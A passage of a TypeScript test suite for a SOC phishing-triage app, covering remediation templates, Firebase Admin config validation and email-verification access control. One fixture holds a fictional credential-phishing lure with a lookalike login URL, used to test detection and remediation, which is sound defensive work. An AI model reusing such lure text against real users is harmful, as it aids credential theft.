      'Authentication-Results: mx.acmecorp.com; spf=fail; dmarc=fail',
    ].join('\n');
    const cleanPre = runLocalPreExtraction(
      cleanHeaders,
      'Please update credentials at https://acmecorp-verify.support/login',
      DEFAULT_ORGANIZATION_CONTEXT
    );
    const cleanTemplates = buildDeterministicRemediationTemplates({
      verdict: 'MALICIOUS',
      mitreTechniqueId: 'T1566.002',
      localPre: cleanPre,
      orgContext: DEFAULT_ORGANIZATION_CONTEXT,
      dateStamp: '20261206',
    });
    const cleanContain = cleanTemplates.get('CONTAIN');
    assert.ok(cleanContain);
    assert.equal(cleanContain.validationNotice, undefined);
    assert.ok(cleanContain.simulationCommand.includes('Subject:"Password Expiration Notice 2026"'));
    assert.ok(cleanContain.simulationCommand.includes('From:"alerts@acmecorp-verify.support"'));
    assert.ok(cleanContain.simulationCommand.includes('-Preview'));

    const cleanEradicate = cleanTemplates.get('ERADICATE');
    assert.ok(cleanEradicate);
    assert.ok(cleanEradicate.simulationCommand.includes("'acmecorp-verify.support'"));
    assert.ok(cleanEradicate.simulationCommand.includes('-WhatIf'));
    assert.ok(cleanEradicate.commandOrRule.includes('-Confirm:$true'));

    // 4. Verify Tier-1 role filter strips simulationCommand & commandOrRule completely
    const tier1Filtered = filterReportForRole(
      { ...localFallback, remediationPlaybook: securedSteps },
      'tier1_analyst'
    );
    for (const step of tier1Filtered.remediationPlaybook ?? []) {
      assert.equal(step.simulationCommand, undefined);
      assert.equal(step.commandOrRule, undefined);
      assert.equal(step.requiresAnalystReview, undefined);
      assert.equal(step.validationNotice, undefined);
    }
  });

  it('validates Firebase Admin SDK service-account JSON, private_key newlines, project ID match, missing env fallback, and singleton init', async () => {
    // Generate a genuine ephemeral 2048-bit RSA PKCS#8 private key at test runtime (zero hardcoded keys)
    const { privateKey } = crypto.generateKeyPairSync('rsa', {
      modulusLength: 2048,
      privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
      publicKeyEncoding: { type: 'spki', format: 'pem' },
    });
    const projectId = 'basic-park-0q7xb';
    const validSaObj = {
      type: 'service_account',
      project_id: projectId,
      client_email: 'firebase-adminsdk-test@basic-park-0q7xb.iam.gserviceaccount.com',
      private_key: privateKey,
    };

    // 1. Valid service-account JSON string
    const validResolved = resolveFirebaseAdminConfig(
      {
        FIREBASE_PROJECT_ID: projectId,
        FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify(validSaObj),
        NODE_ENV: 'production',
        FIREBASE_CHECK_REVOKED: 'false', // Must NEVER disable checkRevoked in production
      },
      projectId
    );
    assert.equal(validResolved.mode, 'service_account');
    assert.equal(validResolved.projectId, projectId);
    assert.equal(validResolved.upstreamCheckRevokedEnabled, true);
    assert.equal(validResolved.serviceAccount?.clientEmail, validSaObj.client_email);

    // 1b. Already-parsed object, single-quoted wrapper, double-encoded JSON, and base64 JSON
    const objResolved = resolveFirebaseAdminConfig(
      { FIREBASE_SERVICE_ACCOUNT_JSON: validSaObj },
      projectId
    );
    assert.equal(objResolved.mode, 'service_account');

    const singleQuoted = resolveFirebaseAdminConfig(
      { FIREBASE_SERVICE_ACCOUNT_JSON: `'${JSON.stringify(validSaObj)}'` },
      projectId
    );
    assert.equal(singleQuoted.mode, 'service_account');

    const doubleEncoded = resolveFirebaseAdminConfig(
      { FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify(JSON.stringify(validSaObj)) },
      projectId
    );
    assert.equal(doubleEncoded.mode, 'service_account');

    const base64Encoded = resolveFirebaseAdminConfig(
      {
        FIREBASE_SERVICE_ACCOUNT_JSON: Buffer.from(JSON.stringify(validSaObj), 'utf8').toString(
          'base64'
        ),
      },
      projectId
    );
    assert.equal(base64Encoded.mode, 'service_account');

    // 2. Missing service-account env var -> falls back cleanly to AI Studio project-ID verification mode
    const missingSa = resolveFirebaseAdminConfig({}, projectId);
    assert.equal(missingSa.mode, 'project_id_only');
    assert.equal(missingSa.projectId, projectId);
    assert.equal(missingSa.serviceAccount, null);

    // 3. Malformed JSON (including "07", truncated JSON, and Web SDK config pasted by mistake)
    for (const badPayload of ['07', '{broken json', '12345', '["not","an","object"]']) {
      assert.throws(
        () =>
          resolveFirebaseAdminConfig(
            { FIREBASE_SERVICE_ACCOUNT_JSON: badPayload },
            projectId
          ),
        (err: unknown) =>
          err instanceof TokenVerificationError &&
          err.code === 'CONFIG_ERROR' &&
          !err.message.includes('PRIVATE KEY')
      );
    }

    // Web SDK config must NOT be accepted as a service account
    assert.throws(
      () =>
        resolveFirebaseAdminConfig(
          {
            FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify({
              apiKey: 'AIzaTestWebKey',
              authDomain: 'basic-park-0q7xb.firebaseapp.com',
              projectId,
            }),
          },
          projectId
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('Firebase Web SDK configuration')
    );

    // 4. Escaped & raw multiline private_key newline normalization + rejection of corrupted private_key
    const doubleEscapedKey = privateKey.replace(/\n/g, '\\\\n');
    const normalizedDouble = normalizeAndValidatePrivateKey(doubleEscapedKey);
    assert.ok(normalizedDouble.includes('\n'));
    assert.ok(!normalizedDouble.includes('\\n'));

    // Raw literal newlines inside JSON string value (pasted directly into env var)
    const rawMultilineJson = `{"project_id":"${projectId}","client_email":"${validSaObj.client_email}","private_key":"${privateKey}"}`;
    const multilineResolved = resolveFirebaseAdminConfig(
      { FIREBASE_SERVICE_ACCOUNT_JSON: rawMultilineJson },
      projectId
    );
    assert.equal(multilineResolved.mode, 'service_account');

    // Corrupted private_key without newlines / invalid PEM must be rejected without leaking the key
    const secretMarker = 'SUPER_SECRET_KEY_MATERIAL_DO_NOT_LEAK';
    assert.throws(
      () =>
        normalizeAndValidatePrivateKey(
          `-----BEGIN PRIVATE KEY----- ${secretMarker} -----END PRIVATE KEY-----`
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        !err.message.includes(secretMarker)
    );

    // 5. Project ID resolution & mismatch checks:
    // 5a. Absent FIREBASE_PROJECT_ID -> defaults to basic-park-0q7xb from firebase-applet-config.json
    const absentEnvProject = resolveFirebaseAdminConfig({});
    assert.equal(absentEnvProject.projectId, projectId);
    assert.equal(absentEnvProject.mode, 'project_id_only');

    // 5b. Explicit FIREBASE_PROJECT_ID matching basic-park-0q7xb -> succeeds
    const matchingEnvProject = resolveFirebaseAdminConfig({ FIREBASE_PROJECT_ID: projectId });
    assert.equal(matchingEnvProject.projectId, projectId);
    assert.equal(matchingEnvProject.mode, 'project_id_only');

    // 5c. FIREBASE_PROJECT_ID set to "07" outside AI Studio -> rejected with CONFIG_ERROR
    assert.throws(
      () =>
        resolveFirebaseAdminConfig(
          { FIREBASE_PROJECT_ID: '07' },
          projectId
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('Firebase project ID mismatch')
    );

    // "07" is NEVER accepted even if firebase-applet-config.json is absent
    assert.throws(
      () => resolveFirebaseAdminConfig({ FIREBASE_PROJECT_ID: '07' }, ''),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('Invalid FIREBASE_PROJECT_ID')
    );

    // 5d. Inside Google AI Studio runtime (APPLET_ID set): stale non-GCP/non-JSON "07" placeholders
    // fall back to authoritative basic-park-0q7xb (never using "07"), while genuinely conflicting
    // project IDs and malformed JSON still fail loudly with CONFIG_ERROR.
    const aiStudioStaleFallback = resolveFirebaseAdminConfig(
      {
        APPLET_ID: '9c527b53-6ae0-45ba-bd52-4ba8ef13f9d2',
        FIREBASE_PROJECT_ID: '07',
        FIREBASE_SERVICE_ACCOUNT_JSON: '07',
      },
      projectId
    );
    assert.equal(aiStudioStaleFallback.projectId, projectId);
    assert.equal(aiStudioStaleFallback.mode, 'project_id_only');
    assert.equal(aiStudioStaleFallback.serviceAccount, null);

    // Genuinely configured conflicting GCP project ID MUST STILL throw CONFIG_ERROR in AI Studio
    assert.throws(
      () =>
        resolveFirebaseAdminConfig(
          {
            APPLET_ID: '9c527b53-6ae0-45ba-bd52-4ba8ef13f9d2',
            FIREBASE_PROJECT_ID: 'other-firebase-prod',
          },
          projectId
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('other-firebase-prod')
    );

    // Genuine malformed JSON in FIREBASE_SERVICE_ACCOUNT_JSON MUST STILL throw CONFIG_ERROR in AI Studio
    assert.throws(
      () =>
        resolveFirebaseAdminConfig(
          {
            APPLET_ID: '9c527b53-6ae0-45ba-bd52-4ba8ef13f9d2',
            FIREBASE_SERVICE_ACCOUNT_JSON: '{broken json',
          },
          projectId
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('not valid JSON')
    );

    // Service account project_id mismatch MUST ALWAYS throw CONFIG_ERROR
    assert.throws(
      () =>
        resolveFirebaseAdminConfig(
          {
            APPLET_ID: '9c527b53-6ae0-45ba-bd52-4ba8ef13f9d2',
            FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify({
              ...validSaObj,
              project_id: 'wrong-firebase-project',
            }),
          },
          projectId
        ),
      (err: unknown) =>
        err instanceof TokenVerificationError &&
        err.code === 'CONFIG_ERROR' &&
        err.message.includes('wrong-firebase-project')
    );

    // Health status helper returns sanitized error without throwing or leaking secrets
    const badStatus = getFirebaseAdminConfigStatus({
      FIREBASE_PROJECT_ID: '07',
      FIREBASE_SERVICE_ACCOUNT_JSON: '07',
    });
    assert.equal(badStatus.ok, false);
    assert.equal(badStatus.mode, 'invalid');
    assert.ok(badStatus.configError?.includes('mismatch'));

    const aiStudioHealthyStatus = getFirebaseAdminConfigStatus({
      APPLET_ID: '9c527b53-6ae0-45ba-bd52-4ba8ef13f9d2',
      FIREBASE_PROJECT_ID: '07',
      FIREBASE_SERVICE_ACCOUNT_JSON: '07',
    });
    assert.equal(aiStudioHealthyStatus.ok, true);
    assert.equal(aiStudioHealthyStatus.mode, 'project_id_only');
    assert.equal(aiStudioHealthyStatus.projectId, projectId);
    assert.equal(aiStudioHealthyStatus.configError, undefined);

    // 6. Real Firebase Admin SDK initialization (project_id_only AND service_account modes) + singleton check
    resetFirebaseAdminCacheForTesting();
    for (const app of getApps()) {
      await deleteApp(app);
    }

    try {
      // 6a. Initialize in project_id_only mode (FIREBASE_PROJECT_ID absent -> uses basic-park-0q7xb)
      const projectOnlyInit = getFirebaseAdminApp({});
      assert.equal(projectOnlyInit.config.mode, 'project_id_only');
      assert.equal(projectOnlyInit.config.projectId, projectId);
      assert.equal(projectOnlyInit.app.options.projectId, projectId);
      assert.equal(getApps().length, 1);

      resetFirebaseAdminCacheForTesting();
      for (const app of getApps()) {
        await deleteApp(app);
      }

      // 6b. Initialize in service_account mode with cert() + duplicate-init protection
      const firstInit = getFirebaseAdminApp({
        FIREBASE_PROJECT_ID: projectId,
        FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify(validSaObj),
        NODE_ENV: 'production',
      });
      const secondInit = getFirebaseAdminApp({
        FIREBASE_PROJECT_ID: projectId,
        FIREBASE_SERVICE_ACCOUNT_JSON: JSON.stringify(validSaObj),
        NODE_ENV: 'production',
      });
      assert.equal(firstInit.app, secondInit.app, 'Firebase Admin SDK must reuse singleton app without duplicate init');
      assert.equal(getApps().length, 1);
      assert.equal(firstInit.config.projectId, projectId);
      assert.equal(firstInit.config.upstreamCheckRevokedEnabled, true);
    } finally {
      resetFirebaseAdminCacheForTesting();
      for (const app of getApps()) {
        await deleteApp(app);
      }
    }
  });

  it('restricts unverified users from SOC operations, allows access after email verification refresh, and separates CONFIG_ERROR responses', async () => {
    const baseUrl = activeHandle!.baseUrl;
    const analystUid = newTestUid('verify-flow');

    // Bootstrap org admin first so org is initialized
    const adminToken = makeValidToken('tok.verify.admin', {
      uid: newTestUid('verify-admin'),
      email: 'verify-admin@acmecorp.com',
      emailVerified: true,
    });
    assert.equal(
      (
        await apiRequest(baseUrl, 'POST', '/api/auth/bootstrap-admin', {
          token: adminToken,
          body: { fullName: 'Verify Admin' },
        })
      ).status,
      201
    );

    // 1. Unverified user signs up / syncs -> receives least-privilege tier1_analyst with emailVerified: false
    const unverifiedToken = makeValidToken('tok.user.unverified', {
      uid: analystUid,
      email: 'new-analyst@acmecorp.com',
      emailVerified: false,
    });
    const syncUnverified = await apiRequest(baseUrl, 'POST', '/api/auth/sync', {
      token: unverifiedToken,
      body: { fullName: 'New Analyst' },
    });
    assert.equal(syncUnverified.status, 201);
    assert.equal((syncUnverified.json.user as { role: string }).role, 'tier1_analyst');
    assert.equal((syncUnverified.json.user as { emailVerified: boolean }).emailVerified, false);

    // 2. Unverified user MUST remain restricted on all protected SOC endpoints (403 EMAIL_NOT_VERIFIED)
    for (const [method, route] of [
      ['GET', '/api/org-context'],
      ['GET', '/api/cases'],
      ['GET', '/api/quota'],
      ['POST', '/api/triage'],
    ] as const) {
      const blocked = await apiRequest(baseUrl, method, route, {
        token: unverifiedToken,
        body: method === 'POST' ? { headers: 'From: a@b.com', body: 'test' } : undefined,
      });
      assert.equal(blocked.status, 403, `Unverified user must be blocked on ${method} ${route}`);
      assert.equal(blocked.json.code, 'EMAIL_NOT_VERIFIED');
    }

    // 3. User clicks verification link -> refreshed Firebase token now has emailVerified: true
    const verifiedToken = makeValidToken('tok.user.verified', {
      uid: analystUid,
      email: 'new-analyst@acmecorp.com',
      emailVerified: true,
    });
    const syncVerified = await apiRequest(baseUrl, 'POST', '/api/auth/sync', {
      token: verifiedToken,
      body: { fullName: 'New Analyst' },
    });
    assert.equal(syncVerified.status, 200);
    assert.equal((syncVerified.json.user as { emailVerified: boolean }).emailVerified, true);
    assert.equal((syncVerified.json.user as { role: string }).role, 'tier1_analyst');

    // Verified Tier-1 user can now access SOC workspace endpoints, but still blocked from admin routes
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/org-context', { token: verifiedToken })).status,
      200
    );
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/cases', { token: verifiedToken })).status,
      200
    );
    assert.equal(
      (await apiRequest(baseUrl, 'GET', '/api/admin/users', { token: verifiedToken })).status,
      403
    );

    // 4. Server CONFIG_ERROR is returned cleanly with HTTP 500 + code: CONFIG_ERROR (never confused with 403 email verification)
    const configErrHandle = await (async () => {
      const app = createApiApp({
        defaultOrgId: currentOrgId,
        verifyToken: async () => {
          throw new TokenVerificationError(
            'CONFIG_ERROR',
            'FIREBASE_SERVICE_ACCOUNT_JSON is not valid JSON.'
          );
        },
      });
      const srv = http.createServer(app);
      await new Promise<void>((resolve) => srv.listen(0, '127.0.0.1', () => resolve()));
      const addr = srv.address();
      if (!addr || typeof addr === 'string') throw new Error('Bind failed');
      return {
        baseUrl: `http://127.0.0.1:${addr.port}`,
        close: () => new Promise<void>((resolve) => srv.close(() => resolve())),
      };
    })();

    try {
      const cfgRes = await apiRequest(configErrHandle.baseUrl, 'POST', '/api/auth/sync', {
        token: verifiedToken,
      });
      assert.equal(cfgRes.status, 500);
      assert.equal(cfgRes.json.code, 'CONFIG_ERROR');
      assert.equal(cfgRes.json.error, 'FIREBASE_SERVICE_ACCOUNT_JSON is not valid JSON.');
    } finally {
      await configErrHandle.close();
    }
  });
});
